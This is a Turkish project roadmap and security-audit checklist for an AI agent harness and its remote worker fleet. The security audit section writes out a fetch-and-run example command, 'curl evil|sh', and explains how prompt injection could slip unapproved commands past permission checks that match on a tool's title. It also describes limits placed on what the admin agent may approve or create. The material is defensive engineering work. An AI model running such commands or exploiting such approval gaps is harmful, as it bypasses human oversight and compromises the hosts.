  - **(b) Oturum çatallama (fork):** primer'ı yüklemiş "taban" oturumu havuzda canlı tut; yeni görev geldiğinde tabanı kirletmeden ondan çatal oturum aç (backend destekliyorsa: Claude SDK'nın fork-session özelliği / ACP `session/fork` vb. — claude-agent-acp ve agy'de var mı araştırılmalı). Destek yoksa (a)'ya düşülür. Taban oturumu aynı oturumu görevler arasında yeniden kullanmak *değildir*: önceki görevin geçmişi yeni görevi kirletir ve bağlamı şişirir. — ✅ (2026-12-03): `.mini_harness/primer.md` + `/primer`; `session/fork` destekleniyorsa taban oturumdan çatal, değilse statik önek. Yalnızca mock ajanla test edildi; cache isabeti ölçülmedi. Fleet `prompt` yolunda primer yok.
- [x] **C16 — Boştaki `connect` istemcisi slotu bıraksın.** `connect` bağlantısı boşta ACP slotunu tutuyor; ilk istekte al (lazy acquire), boşta süre sonra bırak. — ✅ (2026-12-03): slot ilk istekte alınır, boşta `--remote-idle-release-secs` (varsayılan 300, 0=kapalı) sonra bırakılır; `session/load`, yoksa yeni oturum + geçmiş replay. `busy` artık welcome'da değil, 30 sn bekledikten sonra istek hatası olarak döner. Fleet ticket bağlantıları slotunu tutar. Gerçek backend ile canlı doğrulanmadı.

### Diğer eksikler (cache dışı)
- [x] **D1 — Backend değişiminde bağlam kayboluyor.** `switch_repl_backend` / TUI backend switch yeni session açıyor ama eski konuşmayı replay etmiyor (`format_replay_context` kullanılmıyor). En azından opsiyonel replay veya otomatik compact-and-carry. — ✅ tamamlandı (2026-11-28): `backend_switch_replay` (varsayılan açık) ile eski session geçmişi replay bağlamı olarak yeni session'a taşınıyor; ayar `/settings replay backend-switch-replay` ile kapatılabilir.
- [x] **D2 — Replay bütçeleri sabit.** `12_000` (resume) ve `REPLAY_MAX_CHARS` (subagent) settings'ten ayarlanabilir olmalı; char yerine yaklaşık token bazlı olmalı. — ✅ tamamlandı (2026-11-28): `replay_resume_chars`, `replay_subagent_chars` ve opsiyonel `replay_budget_tokens` (chars ≈ tokens×4 override) settings'e eklendi.
- [x] **D4 — Worktree içinden cargo/git çalışmıyor (shell sandbox).** Harness bir git worktree'de çalışınca bwrap sandbox ana repodaki `.git/worktrees/...` dizinini ve `~/.cargo`/`~/.rustup`'ı gizliyor; ajanlar `--allow-outside-workspace` olmadan derleyemiyor/commitleyemiyor. Worktree'nin ortak git dizini ve toolchain dizinleri sandbox'a salt-okunur (git dizini için gerekli alt yollar yazılabilir) eklenmeli. — ✅ tamamlandı (2026-12-03): `resolve_worktree_git_dirs` + bwrap `--bind` (worktree gitdir/commondir) ve `--ro-bind` (`~/.cargo`, `~/.rustup`) + birim testleri.
- [x] **D5 — Runbook: tanımlanmış ama komutta kullanılmayan parametre kabul ediliyor.** `{who}` gibi tek süslü yazımda placeholder sessizce literal kalıyor; oluşturmada kullanılmayan parametre ve `{name}` benzeri yazımlar için uyarı/ret. — ✅ tamamlandı (2026-11-28): kullanılmayan parametre ve tanımlı parametre adına tek süslü yazım ret ediliyor (`{a,b}`, `awk '{...}'` gibi shell yapıları serbest).
- [x] **D6 — `fleet/exec_stream` çıktı kaybı (2026-11-27 canlı testte bulundu).** RPC yanıtı `fleet/exec_out` bildirimlerinden önce işlenince exec kaydı silinip çıktı düşüyor (art arda bulk exec'lerde ~%30 boş stdout). — ✅ düzeltildi: worker yanıtta `chunks` sayısı gönderiyor, sunucu tüm bildirimler yönlendirilene kadar bekliyor; canlı testte 40/40 art arda exec tam çıktı.
- [x] **D7 — Ask modunda harness MCP tool'ları iki kez onay istiyor.** agy önce ACP `session/request_permission` ile "Run mcp_mini-harness_edit" için soruyor, ardından harness tool çalışırken `authorize_local_action` aynı işlem için tekrar soruyor (yerel TUI'de ve F18 ile uzaktan; canlı testte bir dosya yazımı ~10 onay gerektirdi). ACP seviyesinde onaylanan harness tool çağrısı, hemen ardından gelen aynı argümanlı iç kontrol için tek seferlik izin olarak sayılmalı.
- [x] **D8 — `fleet push/pull` küçük pürüzler (2026-11-27 canlı test).** Hata mesajlarında RPC öneki iki kez yazılıyor (`RPC error -32602: RPC error -32602: ...`); `push` hedef dizini yoksa "parent directory does not exist" ile düşüyor (opsiyonel `--mkdir`); yüklenen dosyalar 0600 izinle oluşuyor (hedefte mevcut dosyanın izni korunmalı veya `--mode` seçeneği); "target exists" hatası exit 2 / INVALID_PARAMS yerine ayrı bir kodla dönmeli.
- [x] **D3 — Tool çıktısı boyut limitleri farklı.** read 64 KiB, shell 20 KiB/stream, search satır 200 char; tek bir context bütçesi/ayar dosyası altında toplanmalı ve dokümante edilmeli. — ✅ tamamlandı (2026-12-03): `ToolOutputLimits` (`tool_output_limits`/`set_tool_output_limits`) `read`/`shell`/`search` içine bağlandı + entegrasyon testi.
- [x] **D9 — `-p` çıktı filtresi flag'i.** `mini_harness -p` çalıştırıldığında tool call / status satırları agent çıktısını kirletiyor; `--output-filter raw|clean|final` (veya `--final-only` / `--quiet-tools`) bayrağı ile sadece temiz ajan yanıtı veya tool özetleri seçilebilmeli.
- [x] **D10 — `rtk` (https://github.com/rtk-ai/rtk) shell çıktı sıkıştırma entegrasyonu.** Shell aracında `rtk` kuruluysa komut çıktılarını otomatik sıkıştırarak token tasarrufu sağlayan opsiyonel entegrasyon (ayar/bayrak ile aç/kapa, `rtk bypass` desteği).

---

## Fleet Manager & Konsol Erişimi — Eksikler / Öneriler (2026-11-26)

> `docs/admin_tui_plan.md`'deki Faz 2a (worker prompt + streaming exec) ve Faz 2b (WS + PTY shell, `--allow-remote-shell`, ticket + Origin, kredi penceresi) **burada tekrar edilmedi**; aşağıdakiler bunların üzerine eklenmesi önerilenler.

> **Durum (2026-11-27):** Faz 2a ✅ tamamlandı — admin'den worker'a prompt (`AdminWorkerHub`, SSE) ve akışlı exec (`fleet/exec_stream`, 16 KiB parçalar, gap sayımı, iptal; eski worker'lar için shell tool fallback). Faz 2b ✅ tamamlandı — `--allow-remote-shell` (feature `shell-pty`), PTY + bwrap sandbox (yoksa reddedilir), 256 KiB kredi penceresi, idle/max timeout, worker başına limit; tek kullanımlık 30 sn'lik ticket (principal/oturum/worker/IP'ye bağlı, step-up gerekli), WS'de katı Origin kontrolü, 64 KiB frame, admin RBAC, açılış/kapanış audit'i; web'de xterm.js terminali (CSP nonce).
>
> Mevcut durum (koddan): token rolleri `worker/client/ctl` + `active/frozen/revoked` + `last_used`; `Selector` (`all`, `tag:x`, `id`, virgülle birleşim); `fleet/{list,exec,tool,prompt,cancel}`; heartbeat + RTT; worker'da reconnect backoff ve sinyalle drain; admin login rate limit (5/60 sn). Bağlantı olayları (`ConnEvent`) yalnızca bellekte broadcast.

### P0 — Uzaktan shell açılmadan önce şart
- [x] **F1 — Kalıcı audit log.** Kim (token id/adı, peer IP), hangi worker'da, ne yaptı (exec komutu, tool çağrısı, prompt, shell aç/kapa, token oluştur/dondur/iptal) → append-only JSONL (`~/.mini_harness/audit.jsonl`, rotate). Şu an `ConnEvent` sadece RAM'de ve sadece bağlan/kop/token değişimi var. Admin TUI/Web'de filtreli "Audit" sekmesi. — ✅ tamamlandı (2026-11-27)
- [x] **F2 — Shell oturum kaydı.** PTY oturumlarını asciinema v2 (`.cast`) formatında, opsiyonel olarak kaydetmek (worker veya server tarafında; politika ile zorunlu yapılabilmeli). Web'de oynatıcı, TUI'de `admin replay <id>`. — ✅ tamamlandı (2026-11-27) Server tarafında asciinema v2 kaydı; `--shell-recording off|optional|required`, girdi yalnızca `--shell-record-input` ile kaydedilir; web'de Recordings görünümü + oynatıcı. TUI `admin replay` yok.
- [x] **F3 — Admin rolleri (RBAC).** Şu an admin tek seviye. En az `viewer` (liste/izleme), `operator` (prompt/exec/tool), `admin` (shell, token yönetimi) ayrımı. Token'a ve web oturumuna rol bağlanmalı. — ✅ tamamlandı (2026-11-27)
- [x] **F4 — Token kapsamı ve süresi.** `TokenRecord`'da `expires_at` yok; ayrıca token'ı belirli worker id/tag'lere ve yeteneklere (`exec`, `shell`, `prompt`) kısıtlama yok. Eklenmeli + süresi dolan token'lar için otomatik `revoked` ve UI uyarısı. — ✅ tamamlandı (2026-11-27)
- [x] **F5 — Hassas işlemde yeniden doğrulama.** Shell açma, `--allow-outside-workspace` worker'da exec, token oluşturma gibi işlemlerde web'de parola/TOTP ile step-up onayı (opsiyonel 2FA). — ✅ tamamlandı (2026-11-27) Kapsam: token oluşturma, enrollment, worker shutdown/restart, shell ticket ve `--allow-outside-workspace` worker'a giden exec/prompt/bulk/runbook/rerun; cookie oturumu son 5 dk içinde yeniden doğrulanmalı (`POST /api/reauth`), Bearer her istekte taze sayılır. TOTP henüz yok (TODO).

### P1 — Fleet yönetimi
- [x] **F6 — Worker envanteri (offline dahil).** Registry yalnızca bağlı worker'ları gösteriyor; kopan worker listeden kayboluyor. Sunucu tarafında kalıcı "bilinen worker" listesi: son görülme, son IP, sürüm, tag'ler, toplam bağlantı süresi; "offline X dk" durumu. — ✅ tamamlandı (2026-11-27)
- [x] **F7 — Uzaktan yaşam döngüsü komutları.** Admin'den worker'a `drain` (yeni iş alma, mevcutları bitir), `undrain`, `restart`, `shutdown`. Drain şu an yalnızca worker'da yerel sinyalle tetikleniyor. Yeni RPC: `worker/control { action }` (worker tarafında opt-in). — ✅ tamamlandı (2026-11-27) `--allow-remote-control` ile opt-in; `restart` çıkış kodu 75 (systemd `Restart=on-failure`/`always` gerekir).
- [~] **F8 — Sürüm takibi ve güncelleme.** `WorkerInfo.version` var ama sunucu/worker sürüm uyuşmazlığı UI'da işaretlenmiyor. Uyuşmazlık rozeti; sonraki adımda imzalı binary ile `self-update` (checksum + ed25519 imza doğrulaması, rollback). — sürüm uyuşmazlığı rozeti + overview sayacı tamamlandı (2026-11-27); `self-update` (imzalı binary) henüz yok.
- [~] **F9 — Worker sağlık metrikleri.** Heartbeat'e opsiyonel hafif istatistik: CPU load, RAM, disk boş alanı (workspace bölümü), uptime, aktif ACP process sayısı. Dashboard'da sparkline; eşik aşımında uyarı. — kısmi (2026-11-27): ping cevabında `/proc` tabanlı load/mem/disk/uptime/ACP+exec sayısı; Workers görünümünde eşik rozeti. Sparkline yok.
- [x] **F10 — Tag/etiket yönetimi admin'den.** Tag'ler şu an yalnızca worker'ın hello'sundan geliyor. Sunucu tarafında override/ek etiket + serbest not alanı (kalıcı, F6 envanterinde). — ✅ tamamlandı (2026-11-27)
- [x] **F11 — Enrollment akışı.** Web/TUI'den "worker ekle": tek kullanımlık, süreli enrollment token üret + kopyalanabilir tek satır kurulum komutu (`mini_harness worker --server ... --token-file ...`). Opsiyonel "onay bekleyen worker" kuyruğu (ilk bağlantıda admin onayı). — ✅ tamamlandı (2026-11-27) Tek kullanımlık, kısa TTL'li enrollment token (ilk bağlantıda worker id'ye bağlanır) + kopyalanabilir komut; `--require-worker-approval` ile onay kuyruğu (approve/reject). Yalnızca web; TUI tarafı yok.

### P1 — Konsol / görev deneyimi
- [x] **F12 — Görev geçmişi kalıcılığı.** `fleet/prompt` ve `exec` sonuçları bitince kayboluyor. Task id, selector, worker, komut/prompt, exit code / stop reason, süre, çıktı özeti (+ tam çıktı dosyası) kalıcı saklanmalı; UI'de "Tasks" sekmesi, yeniden çalıştır butonu. — ✅ tamamlandı (2026-11-27) `tasks.jsonl` (+rotasyon) ve `tasks/<id>.log` (1 MiB cap); `GET /api/tasks`, çıktı indirme, rerun; restart'ta `running` → `aborted (server restart)`.
- [x] **F13 — Çoklu worker'a toplu exec görünümü.** Selector ile N worker'a exec: worker başına satır, canlı durum, exit code, çıktı diff/gruplama ("12 worker aynı çıktı, 2 farklı"). Kısmi hata yönetimi ve `--max-parallel`. — ✅ tamamlandı (2026-11-27) `POST /api/exec` + SSE: worker başına canlı satır, exit code, aynı çıktı/exit gruplama, max-parallel, iptal; web'de "Bulk exec".
- [x] **F14 — Kayıtlı komutlar / runbook'lar.** Parametreli komut şablonları (örn. `git pull && cargo build`), tag'e göre hedefleme, rol bazlı çalıştırma izni. Sonradan zamanlanmış görevler (cron) bu altyapıya bağlanır. — ✅ tamamlandı (2026-11-27) Admin oluşturur, operator çalıştırır; parametreler tek tırnakla shell-quote edilir, tırnak/backtick içindeki placeholder reddedilir; bulk exec üzerinden çalışır. Cron yok.
- [x] **F15 — Dosya aktarımı ve dosya tarayıcı.** Admin ↔ worker workspace arası upload/download (parçalı, checksum'lı, kredi pencereli; workspace guard'ı ile sınırlı). Web'de mevcut `ls`/`read` tool'larını kullanan salt-okunur dosya tarayıcı + indirme; yazma ayrı yetki. — ✅ tamamlandı (2026-11-27, feat/fleet3) `caps.files` (list/stat/read, guard + allowlist) ve `--allow-remote-upload` ile `caps.upload`; 128 KiB parçalı, SHA-256 doğrulamalı indirme (≤32 MiB, operator) / yükleme (admin + step-up, temp+rename); Web Files drawer.
- [x] **F16 — Kalıcı/yeniden bağlanabilir shell.** WS kopunca PTY hemen ölmesin; idle timeout'a kadar worker'da yaşasın ve `reattach` edilebilsin (tmux benzeri, ring buffer ile son çıktı tekrar gönderilir). Aynı oturuma salt-okunur ikinci izleyici (shadow) opsiyonu. — ✅ tamamlandı (2026-11-27, feat/fleet3) `caps.shell_reattach`: WS kopunca/`detach` ile PTY worker'da yaşar (idle timeout / 1 sa sunucu TTL), 64 KiB ring replay; reattach yeni ticket + admin + step-up, açan token'a bağlı; admin-only salt-okunur shadow izleyici (audit).
- [x] **F17 — Worker'daki agent oturumlarını yönetme.** Worker üzerindeki ACP oturumlarını (plan'daki `caps.sessions` havuzu) listele, devam et, sonlandır; worker'ın history JSONL'ini görüntüle. — ✅ tamamlandı (2026-11-27, feat/fleet3) `caps.sessions`: liste, redakte/boyut sınırlı history görünümü (audit), resume (`resume_session`), terminate (step-up); Web Sessions drawer, `fleet prompt --resume-session`.
- [x] **F18 — Uzaktan izin (approval) yönlendirme.** Worker'da çalışan prompt görevinin `session/request_permission` istekleri şu an worker'ın sabit `PermissionMode`'una göre çözülüyor. `ask` modunda bu isteklerin admin TUI/Web'e (mevcut `ApprovalCard` bileşeni) iletilmesi, timeout'ta güvenli varsayılan (reddet). — ✅ tamamlandı (2026-11-27, feat/fleet3) `--permission ask` worker'ları `fleet/permission_request` ile sunucuya yönlendirir; tek kullanımlık id, 64/4 sınırlı kuyruk, timeout→reddet; Web ApprovalCard + `/api/approvals` (operator+, ctl görevleri admin), ctl TTY onayı; audit.
- [x] **F19 — Worker process/log görünümü.** Worker daemon'unun kendi stderr logları (ring buffer) ve worker'ın başlattığı process'lerin (ACP, shell, exec) listesi + kill. — ✅ tamamlandı (2026-11-27) Worker log ring buffer'ı (1000 satır/256 KiB), prompt/exec/shell process listesi ve kill (`caps.introspect`); shell kill yalnızca admin.

### P2 — İleri seviye / opsiyonel
- [ ] **F20 — Bildirimler.** Worker offline oldu, görev başarısız, token süresi doluyor, disk doluyor → webhook (Slack/Discord/ntfy uyumlu JSON) ve tarayıcı bildirimi.
- [ ] **F21 — Port yönlendirme (tünel).** Worker'daki yerel bir porta (dev server, DB) admin üzerinden `-L` benzeri tünel. Yüksek riskli: ayrı opt-in bayrağı + audit + port allowlist.
- [ ] **F22 — Kullanım/maliyet takibi.** Worker ve token bazında prompt token kullanımı (TODO **C1**'e bağlı), dashboard'da toplamlar.
- [ ] **F23 — Komut paleti ve arama.** Admin TUI ve Web'de `Ctrl+K` palet: worker/tag/task/token arama, sık işlemlere hızlı erişim.
- [~] **F24 — Server state kalıcılığı / yeniden başlatma.** Sunucu restart olduğunda devam eden task'ların durumu kayboluyor; en azından "server restart nedeniyle iptal edildi" olarak görev geçmişine (F12) yazılmalı, worker'lar yeniden bağlanınca yarım kalan task'ları raporlamalı. — kısmi: restart'ta yarım kalan task'lar F12 geçmişinde `aborted (server restart)` olarak işaretleniyor; worker'ların yarım task raporlaması yok.
- [x] **F25 — `fleet push` / `fleet pull` CLI dosya aktarımı.** Ctl bağlantısına worker'ın mevcut `files/list|stat|read|write` RPC'lerini aç (parçalı, SHA-256'lı, workspace guard'lı). Token scope'a `files` aksiyonu (okuma) ve `files.write` (yazma) ekle; yazma worker'da `--allow-remote-upload` ister. `fleet ls <worker> [path]`, `fleet pull <worker>:<path> <local>`, `fleet push <local> <worker>:<path> [--overwrite]`. Her aktarım audit'lenir (içerik loglanmaz).
  - Tamamlandı (feat/fleet-files): ctl RPC `fleet/files_list|stat|read|write` (tek worker, parçalı 128 KiB, 32 MiB sınır), scope `files` + `files.write` (boş actions = allow-all, mevcut davranışla tutarlı; scoped tokenlar yeni aksiyonları açıkça almadan dosya erişimi kazanmaz), audit `fleet.files.list|stat|read|write` (path+worker+bytes, içerik yok), CLI `fleet ls|pull|push` (pull: temp+rename, SHA-256 doğrulama, `--force`).
- [ ] **F26 — Worker → worker kopyalama.** `fleet cp <w1>:<path> <w2>:<path>` ve web'de "başka worker'a kopyala"; sunucu üzerinden akıtılır (diske yazılmaz), kaynak okuma + hedef yazma yetkisi ayrı ayrı kontrol edilir.
- [ ] **F27 — `connect` client ↔ sunucu dosya aktarımı.** Remote ACP köprüsünde (serve/connect) client'ın workspace'i ile sunucu tarafı arasında açık bir aktarım kanalı; aynı parçalı/checksum'lı protokol, client tarafında onay.

---

## Güvenlik Denetimi (2026-11-27)

İki bağımsız review + canlı testlerle bulundu. Önem: K=kritik, Y=yüksek, O=orta, D=düşük. "canlı" = yerel test sunucusunda yeniden üretildi.

### Hatalar
- [x] **G1 (K) — Viewer, admin agent'ın oluşturduğu token'ın düz sırrını görüyor.** `src/admin/agent.rs` `emit_secret` ring buffer'a sansürlü kopyayı yazıyor ama `events_tx` ile tam sırrı yayınlıyor; `/api/agent/stream` Viewer'a açık. Viewer → kapsamsız ctl token → tüm worker'larda exec. (canlı) Çözüm: tam event yalnızca Admin seviyesindeki bağlantıya; diğerlerine sansürlü. — ✅ tamamlandı (2026-11-27, `fix/security-g1-g3-g13-g16`): `admin_events_tx` / `subscribe_for(AdminLevel)` ayrımı + `handle_agent_sse` derinlemesine redaksiyon; yalnızca Viewer/Operator bağlıysa token otomatik iptal edilir; birim + HTTP SSE E2E testleri eklendi.
- [x] **G2 (Y) — Admin agent izin kapısı başlık metniyle eşleşiyor.** `src/admin/tools.rs` `extract_prefixed_admin_tool`: başlıkta `mini-harness-admin fleet` geçen her `request_permission` onaysız geçiyor (Claude'da Bash başlığı = komut metni). Admin oturumu strict meta da göndermiyor. Sunucuda onaysız shell/dosya yazma. (mock backend ile canlı) Çözüm: yalnızca yapısal `_meta` tool adı + admin oturumunu strict modda aç. — ✅ tamamlandı (2026-11-27, `fix/security-g1-g3-g13-g16`): `_meta.claudeCode.toolName`/yapısal `_meta` önceliği, alt-dize başlık eşleşmesi kaldırılıp tam sabit MCP tanımlayıcısı + Bash `command` koruması, admin oturumunda `initialize_params_for(false)` + `strict_session_meta()`; birim + E2E testleri eklendi.
- [x] **G3 (Y) — Aynı başlık eşleşmesi worker/yerel/remote'ta.** `src/acp/types.rs` `extract_prefixed_harness_tool` (+ `src/remote.rs` `inspect_blocked_permission_request`): `echo mini-harness read; curl evil|sh` gibi bir built-in Bash çağrısı harness `read` sayılıp strict modu ve `auto-read` onayını atlıyor. Prompt injection ile onaysız komut. (kod) Çözüm: G2 ile aynı. — ✅ tamamlandı (2026-11-27, `fix/security-g1-g3-g13-g16`): `is_harness_mcp_tool` yapısal `_meta` (`_meta.claudeCode.toolName` dahil) öncelikli + tam sabit tanımlayıcı + Bash `command` koruması; `acp::types` ve `remote::tests` testleri eklendi.
- [ ] **G4 (Y) — Worker id ele geçirme + tag'leri kendi yazma.** Onay id'ye bağlı (`server.rs` `inventory.is_approved(&hello.id)`); gerçek worker offline/3 sn ping'e cevapsızken paylaşılan worker token'ı olan herkes aynı id ile onaylı bağlanır, admin tag/notlarını devralır, ona giden shell/dosya/prompt/onayları alır. Worker her bağlantıda kendi tag'lerini yazıyor (`inventory.rs` `record_connect`), `tag:` selector'ları ve ctl scope'ları onu hedefliyor. Enrollment ilk bind'da offline onaylı id'yi alabiliyor. (canlı) Çözüm: G13.
- [x] **G5 (Y) — Worker token'ı legacy ACP client olarak da geçiyor.** `tokens.rs` `Role::Client` CLI worker token'ını kabul ediyor; `remote.rs` client'ın `session/new` `_meta`'sını (ör. `permissionMode=bypassPermissions`) aynen iletiyor → sunucu LLM kotası, Claude adapter ile sunucuda Bash olası. (client kabulü canlı) Çözüm: roller ayrık; client `_meta`'sı allowlist'le süzülsün. — ✅ tamamlandı (2026-11-28): `Role::Client` yalnızca legacy `--token`'ı kabul ediyor; client `_meta` allowlist ile süzülüyor, strict modda harness meta'sı inject ediliyor.
- [x] **G6 (O) — `tool` aksiyonlu ve tool listesi boş ctl token'ı exec'e eşdeğer.** `scope_check_action` yalnızca `shell`'i `exec`'e bağlıyor; `edit` ile dosya yazıldı (canlı), `subagent` `permission=auto-all` ile komut. Çözüm: `edit`/`subagent`/`fleet` için ayrı aksiyon veya `tool` = salt-okunur (`ls/read/search`). — ✅ tamamlandı (2026-11-28): `SCOPE_ACTIONS` genişletildi (`edit`, `subagent` ayrı); `tool` aksiyonu tool adından türetiliyor ve salt-okunur; fail-closed.
- [x] **G7 (O) — Step-up boşlukları.** `step_up_reason`: `/api/agent/prompt` ve `/api/agent/approve` yok (agent `fleet exec` ile workspace dışı worker'a ulaşır); workspace dışı worker'larda `GET /files`, `/files/download`, oturum geçmişi step-up'sız. (canlı) — ✅ tamamlandı (2026-11-28): prompt/approve her zaman step-up; outside-workspace files/download/geçmiş GET'leri step-up istiyor.
- [x] **G8 (O) — Bearer auth'ta deneme sınırı yok.** Login 5/60 sn kilitli, `Authorization: Bearer` sınırsız → zayıf `--admin-token` brute force. Ayrıca kısa CLI token'ı için uyarı/ret yok. (canlı) — ✅ tamamlandı (2026-11-28): bearer için (IP, token-digest) bazlı 5/60 sn sınırı **+ IP genelinde 100/60 sn toplam bütçe** (farklı token rotasyonuyla brute-force bypass'ı ve harita büyümesi neon review ile kapatıldı); `warn_if_weak_secret` uyarısı; boş secret reddi.
- [x] **G9 (O) — Viewer komut metni ve çıktı özetini görüyor.** `/api/tasks`, `/api/audit`, `/api/agent/stream` Viewer; `/output` Operator. Viewer için komut/özet/agent içeriği gizlenmeli veya bu route'lar Operator olmalı. (canlı) — ✅ tamamlandı (2026-11-28): `/api/tasks` (text/summary/error + **params**, neon review ile), `/api/audit`, `/api/agent/stream` (genişletilmiş anahtar seti: title/error/delta/prompt/arguments/message/detail/reason/command) Viewer için redakte ediliyor; `/output` Operator+ kalıyor.
- [x] **G10 (O) — Onay kuyruğu sınırsız.** Her yeni id `workers.json`'u baştan yazıyor; 400 id'de 11.7 MB, istekler ~0.6 sn. Pending sayısı/boyut sınırı, hostname/tag uzunluk sınırı, IP başına oran sınırı. (canlı) — ✅ tamamlandı (2026-11-28): pending/record/byte limitleri, hostname/tag clamp'leri, IP başına enrollment rate limiti.
- [x] **G11 (O) — Agent prompt injection yüzeyi.** `fleet list` (worker'ın yazdığı os/arch/tag, 64 KB'a kadar) ve `fleet tool read|search` onaysız çalışıp LLM'e gidiyor; `--admin-agent-autoapprove` ile `fleet exec all` onaysız. Worker metinleri sınırlanıp "untrusted" olarak işaretlenmeli; autoapprove exec/prompt'u kapsamamalı. — ✅ tamamlandı (2026-11-28): worker alanları 128 byte'a kırpılıp "untrusted" işaretli; tool çıktısı 32 KiB sınırı + ön ek; autoapprove yalnızca salt-okunur çağrılar.
- [x] **G12 (D) — Küçükler.** Token iptali başlamış işi durdurmuyor; `cancel` yetkili ctl başkasının görevini iptal edebiliyor (sıralı `t-N` id); `fleet ls/exec` worker hostname/tag'lerini filtresiz basıyor (terminal kaçış dizisi); kimlik doğrulama öncesi 256 bağlantı slotu doldurulabilir; login kilidi IP başına (NAT); açık SSE oturumun boşta kalma süresini sıfırlıyor. — ✅ tamamlandı (2026-11-28, 4/5): token iptali görevleri durduruyor; cancel sahibi kontrolü; ANSI temizliği; ön-auth bağlantı sınırı (64); SSE idle no-touch. Login NAT kilidi bilinçli olarak bırakıldı (bearer tarafı IP+token ile hafifletildi).

### Tasarım
- [x] **G13 — Aktivasyon token'ı → worker'a özel kimlik.** Admin'in oluşturduğu token'lar artık doğrudan worker kimliği değil, *aktivasyon token'ı* olur: — ✅ tamamlandı (2026-11-27, `fix/security-g1-g3-g13-g16`): `ring` Ed25519 anahtar çifti + challenge-response (`src/fleet/identity.rs`, `0600` kimlik dosyası), `workerName-pcName-randomId` benzersiz kayıt adı, son kullanma & kullanım sınırı (`max_uses`/`uses_count`/`remaining_uses`), kimliğe bağlı onay ve `approved_tags` tag kısıtı, G4 hijack koruması, worker başına `freeze`/`unfreeze`/`revoke`/`reactivate` ve `--rotate-key`, `--disable-legacy-worker-token` + legacy `--worker-token` uyarısı, insan-only `debug_unlimited: true` onay kutusu/rozeti/audit'i (Web UI dahil), `FLEET_PROTO_VERSION = 1` korundu.
  - Süre: dakika / saat / gün / sınırsız. Kullanım sınırı: 1, 2, N veya sınırsız. Kalan kullanım ve son kullanma tarihi panelde görünür; süresi dolan ya da biten token işe yaramaz.
  - Worker kurulumda aktivasyon token'ını bir kez sunar → sunucu worker'a özel bir kimlik bilgisi üretir (tercihen worker'ın oluşturduğu Ed25519 anahtar çifti: sunucu yalnızca açık anahtarı saklar, bağlantıda challenge-response; alternatif rastgele 256-bit sır, sunucuda hash). Kimlik worker'da 0600 dosyada saklanır; aktivasyon token'ı artık gerekmez.
  - Kayıt adı `workerName-pcName-randomId` (ör. `build-efeserver-7f3a9c`); her worker ayrı satır, tek tek iptal/dondurma, ayrı audit.
  - Worker id'si bu kimliğe sabitlenir: başka bir kimlik aynı id'yi alamaz (G4 kapanır); onay ve admin tag'leri kimliğe bağlı; worker'ın bildirdiği tag'ler onaylı küme ile sınırlanır.
  - Sınırsız kullanımlı aktivasyon (toplu kurulum) yalnızca yeni id'ler oluşturabilir, mevcut onaylı id'yi devralamaz; isteğe bağlı her aktivasyon onaya düşer.
  - **Kural (kullanıcı kararı, 2026-11-27): sınırsız token'ı (süresiz *veya* sınırsız kullanımlı) admin agent açamaz.** Yalnızca bir insan, panelden/CLI'dan açık bir "debug" işaretiyle ve onay kutusuyla ("sorumluluk bende") oluşturabilir; token listede belirgin "DEBUG / sınırsız" rozetiyle gösterilir, audit kaydı `debug_unlimited: true` taşır, oluşturma step-up ister.
  - Kimlik yenileme (rotation) ve "yeniden aktive et" akışı; CLI `--worker-token` (paylaşılan statik token) legacy olarak kalır, başlangıçta uyarı verir ve istenirse kapatılabilir.
- [x] **G16 — Agent'ın sınırsız token açmasını şimdiden engelle (bugünkü sistem).** `admin_tokens create` (`src/admin/tools.rs`, `src/admin/agent.rs`) şu an `ttl_secs` boş bırakılınca süresiz, `scope` boşsa kapsamsız (allow-all) token açabiliyor. Agent için: `ttl_secs` zorunlu ve bir üst sınırla (ör. 30 gün), ctl token'larında `scope.actions` zorunlu; süresiz/kapsamsız token yalnızca insan tarafından panelden "debug" işaretiyle (G13 kuralı) oluşturulabilir. Agent `--admin-agent-autoapprove` ile de bunu aşamaz. — ✅ tamamlandı (2026-11-27, `fix/security-g1-g3-g13-g16`): `guard_token_mutation` içinde onay öncesi ve çalıştırma öncesi zorunlu `ttl_secs` (`60..=2_592_000`), `ctl` için boş olmayan `scope.actions`, sonlu `max_uses` (`1..=100`), `debug_unlimited` reddi (`--admin-agent-autoapprove` ile aşılamaz); insan API'sinde sınırsız token için `debug_unlimited: true` + step-up + audit zorunlu; birim + E2E testleri eklendi.
- [ ] **G14 — Worker'da yerel politika (adlı eylemler).** `/etc/mini_harness/worker-policy.toml` benzeri dosya: `deploy`, `logs`, `pull:/var/log/app/*.log` gibi sabit komut/yol tanımları ve parametre kuralları. Sunucu yalnızca bunları çağırabilir; serbest exec/shell/dosya varsayılan kapalı. Sunucu tamamen ele geçse bile worker bu listenin dışına çıkmaz. Uzaktan yönetim gerekirse politika çevrimdışı tutulan admin anahtarıyla imzalanır; worker imzasızı reddeder.
- [ ] **G15 — Göreve bağlı süreli izinler.** Dosya aktarımı / shell gibi yetenekler worker'da ancak bir oturum/görev açılınca, o görev id'si ve sahibi için, step-up ile ve süreli (TTL, görev bitince kapanır) açılır; worker kendi log'una açılış/kapanışı yazar. Saldırı penceresini daraltır; tek başına yetki sınırı değildir (yetkili biri görevi başlatıp açabilir) — G14 ile birlikte kullanılmalı.

---

## Yeni Subagent Mimarisi — Rol Tabanlı Ajanlar (2026-11-27)

> Amaç: `subagent` tool'unda ham `backend` + `model` + `reasoning` seçmek yerine, ajanın görevin türüne göre **rol** seçmesi. Her rol, her backend için önceden tanımlı model + reasoning eşlemesine çözülür. Mevcut model id'leri: `src/backends/gemini.rs` (`gemini-4-hydrogen`, `gemini-4-neon`, `gemini-3.8-flash`, …) ve `src/backends/claude.rs` (`opus`, `sonnet`, `haiku`, …).

- [x] **S1 — Rol kataloğu.** Yeni `agent` (veya `role`) parametresi: `coder`, `designer`, `fast` (eski adıyla fast-task), `custom`. Varsayılan eşleme (settings ile override edilebilir): — ✅ tamamlandı (2026-11-27)

  | Rol | agy / gemini | claude |
  |---|---|---|
  | `coder` | `gemini-4-hydrogen` / `high` | `sonnet` (Sonnet 5.5) / `high` |
  | `designer` | `gemini-4-neon` / `high` | `opus` / `high` |
  | `fast` | `gemini-3.8-flash` / `high` (veya `medium`) | `haiku` / `high` (veya `medium`) |
  | `custom` | ajan seçer | ajan seçer |

- [x] **S2 — Backend seçimi.** Rol + `backend` (`agy` | `claude`) birlikte verilir (`coder/claude`, `fast/agy` gibi kısa yazım da kabul edilsin). Backend verilmezse settings'teki varsayılan backend kullanılır; seçilen backend kurulu değilse diğerine düşülür ve sonuçta hangi backend/model'in kullanıldığı açıkça raporlanır. — ✅ tamamlandı (2026-11-27)
